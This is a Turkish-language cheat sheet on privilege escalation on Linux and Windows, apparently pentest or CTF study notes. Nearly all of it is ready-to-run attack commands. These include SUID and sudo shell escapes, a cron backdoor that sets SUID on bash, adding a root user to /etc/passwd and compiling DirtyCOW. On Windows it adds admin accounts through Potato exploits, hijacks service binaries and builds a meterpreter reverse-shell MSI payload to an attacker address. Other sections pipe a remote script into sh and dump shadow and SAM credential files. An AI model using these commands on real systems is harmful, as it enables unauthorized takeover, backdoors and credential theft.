# ⬆️ Privilege Escalation

> Linux ve Windows sistemlerde düşük yetkili kullanıcıdan root/SYSTEM yetkisine yükselme teknikleri.

---

## 📖 Privilege Escalation Nedir?

```text
Düşük yetkili hesaptan (www-data, user) daha yüksek yetki almak.

Hedef:
  Linux  : root
  Windows: NT AUTHORITY\SYSTEM veya Administrators

Yöntemler:
  Kernel exploit       → İşletim sistemi açığı
  Yanlış yapılandırma  → SUID, sudo, yazılabilir servis
  Zayıf servis         → Zayıf izinli Windows servisi
  Kimlik bilgisi       → Parola yeniden kullanımı
  Scheduled task/Cron  → Yazılabilir betik
```

---

## 🐧 Linux Privilege Escalation

### Hızlı Kontroller

```bash
# Kim olduğunu ve yetkilerini öğren
whoami
id
sudo -l                    # Sudo hakları (ALTIN!)
cat /etc/passwd            # Kullanıcı listesi
cat /etc/shadow 2>/dev/null # Hash'ler (root ise)

# İşletim sistemi ve kernel
uname -a
cat /etc/os-release
cat /proc/version

# Çalışan servisler
ps aux
ps aux | grep root         # Root olarak çalışanlar
netstat -antp
ss -antp
```

### SUID Dosyaları (En Kritik)

```bash
# SUID bul
find / -perm /4000 2>/dev/null
find / -perm -u=s -type f 2>/dev/null

# GTFOBins → https://gtfobins.github.io/
# Örnek: /usr/bin/find SUID ise
find . -exec /bin/bash -p \; -quit     # root bash!

# Örnek: /usr/bin/vim SUID ise
vim -c ':!/bin/bash'

# Örnek: /usr/bin/python3 SUID ise
python3 -c 'import os; os.execl("/bin/bash", "bash", "-p")'

# /usr/bin/nmap (eski sürüm)
nmap --interactive
!sh

# /usr/bin/less SUID
less /etc/passwd
!/bin/bash
```

### Sudo Yetki İstismarı

```bash
# Sudo listesi
sudo -l

# Eğer "ALL" varsa direkt root
sudo /bin/bash
sudo su

# Eğer belirli komut varsa GTFOBins kontrol et
# sudo /usr/bin/find → GTFOBins: sudo find . -exec /bin/sh \; -quit
# sudo /usr/bin/python3 → sudo python3 -c 'import os; os.system("/bin/bash")'
# sudo /usr/bin/awk → sudo awk 'BEGIN {system("/bin/bash")}'
# sudo /usr/bin/vim → sudo vim -c ':!/bin/bash'
# sudo /usr/bin/less → sudo less /etc/passwd → !/bin/bash
# sudo /usr/bin/man → sudo man man → !/bin/bash
# sudo /usr/bin/nano → sudo nano → ^R^X → reset; bash 1>&0 2>&0
```

### Yazılabilir Cron İşleri

```bash
# Cron işlerini kontrol et
cat /etc/crontab
ls -la /etc/cron*
crontab -l
cat /var/spool/cron/crontabs/* 2>/dev/null

# Root'un çalıştırdığı betiği bul ve değiştir
# Örnek: /etc/crontab → * * * * * root /opt/yedek.sh
ls -la /opt/yedek.sh              # Yazılabilir mi?
echo "chmod +s /bin/bash" >> /opt/yedek.sh
# 1 dakika bekle, sonra:
bash -p                           # SUID bash → root!

# Cron betik PATH manipülasyonu
# Cron'da: * * * * * root script.sh (PATH'e dikkat)
# PATH=/home/kali:/usr/bin varsa:
echo "chmod +s /bin/bash" > /home/kali/script.sh
chmod +x /home/kali/script.sh
# 1 dakika bekle → bash -p
```

### Yazılabilir /etc/passwd

```bash
# Yazılabilir mi?
ls -la /etc/passwd

# Yeni root kullanıcı ekle
openssl passwd -1 -salt hack yenisifre
# Çıktı: $1$hack$...hash...

echo 'hacker:$1$hack$...hash...:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker                        # root yetkisiyle giriş!
```

### Kernel Exploit

```bash
# Kernel sürümü
uname -r
# Örnek: 5.4.0-42-generic

# Exploit ara
searchsploit linux kernel 5.4
searchsploit "local privilege escalation" linux

# DirtyCOW (CVE-2016-5195)
# Linux kernel < 4.8.3
searchsploit dirty cow
searchsploit -m 40839

gcc -pthread 40839.c -o dirtycow -lcrypt
./dirtycow /etc/passwd 'firefart:$1$hack$xxx:0:0::/root:/bin/bash'
su firefart
```

### LinPEAS (Otomatik Keşif)

```bash
# İndir ve çalıştır
wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh

# Direkt çalıştır (internet varsa)
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh

# Renk kodu:
# Kırmızı/Sarı = Yüksek olasılıklı privesc vektörü
# Mavi = İlginç bilgi
```

---

## 🪟 Windows Privilege Escalation

### Hızlı Kontroller

```powershell
# Kullanıcı bilgisi
whoami
whoami /priv                   # Yetkiler (SeImpersonate = Potato!)
whoami /groups
net user
net localgroup administrators

# Sistem bilgisi
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"

# Servisler
sc query
Get-Service
net start                      # Çalışan servisler

# Zamanlanmış görevler
schtasks /query /fo LIST /v
Get-ScheduledTask

# Açık portlar
netstat -ano
```

### SeImpersonatePrivilege → Potato Saldırıları

```bash
# whoami /priv çıktısında:
# SeImpersonatePrivilege → Enabled → KAZANDIK

# JuicyPotato (Windows 2019 öncesi)
JuicyPotato.exe -l 1337 -p cmd.exe -t *

# PrintSpoofer (Windows 10/2019)
PrintSpoofer.exe -i -c cmd.exe

# GodPotato (modern, evrensel)
GodPotato.exe -cmd "cmd /c whoami"
GodPotato.exe -cmd "cmd /c net user hacker P@ss123 /add && net localgroup Administrators hacker /add"

# RoguePotato
RoguePotato.exe -r SALDIRGAN_IP -e "cmd.exe"
```

### Zayıf Servis İzinleri

```cmd
:: AccessChk (Sysinternals) ile zayıf servis bul
accesschk.exe -uwcqv "Authenticated Users" * 2>nul
accesschk.exe -uwcqv * 2>nul | findstr /i "RW SERVICE_ALL_ACCESS"

:: Powershell ile
Get-Acl -Path HKLM:\SYSTEM\CurrentControlSet\Services\zafiyet_servis

:: Servis binary'sini değiştir
sc config zafiyet_servis binPath= "cmd /c net user hacker P@ss123! /add"
sc stop zafiyet_servis
sc start zafiyet_servis
```

### AlwaysInstallElevated

```cmd
:: Registry kontrol
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

:: Her ikisi 1 ise:
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f msi -o payload.msi
msiexec /quiet /qn /i payload.msi   # SYSTEM olarak çalışır!
```

### WinPEAS (Otomatik Keşif)

```powershell
# İndir ve çalıştır
.\winPEASx64.exe
.\winPEASx64.exe quiet servicesinfo

# PowerUp.ps1
. .\PowerUp.ps1
Invoke-AllChecks
```

---

## 🔐 Kimlik Bilgisi Avı

```bash
# Linux
cat /etc/passwd
cat /etc/shadow
find / -name "*.conf" -exec grep -i "password" {} \; 2>/dev/null
find / -name "config.php" 2>/dev/null | xargs grep -i "pass"
history | grep -i "pass\|user\|ssh"

# Windows
cmdkey /list                   # Kayıtlı kimlik bilgileri
dir /S /B *pass* *cred* *vnc* 2>nul
type C:\Windows\repair\SAM     # SAM yedek
type C:\Windows\repair\SYSTEM

# PowerShell geçmişi
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

---

## 🎯 Özet

```diff
+ sudo -l → İlk bakılacak yer (sudo ALL = direkt root)
+ SUID dosyalar → GTFOBins → Instant root
+ Yazılabilir cron betiği → Root cron çalıştırıyor mu?
+ SeImpersonatePrivilege + GodPotato = Windows SYSTEM
+ LinPEAS / WinPEAS otomatik keşif için şart
+ AlwaysInstallElevated = MSI payload ile SYSTEM
+ /etc/passwd yazılabilir → Yeni root kullanıcı ekle
+ Kernel exploit son çare ama çok etkili (DirtyCOW vb.)
```
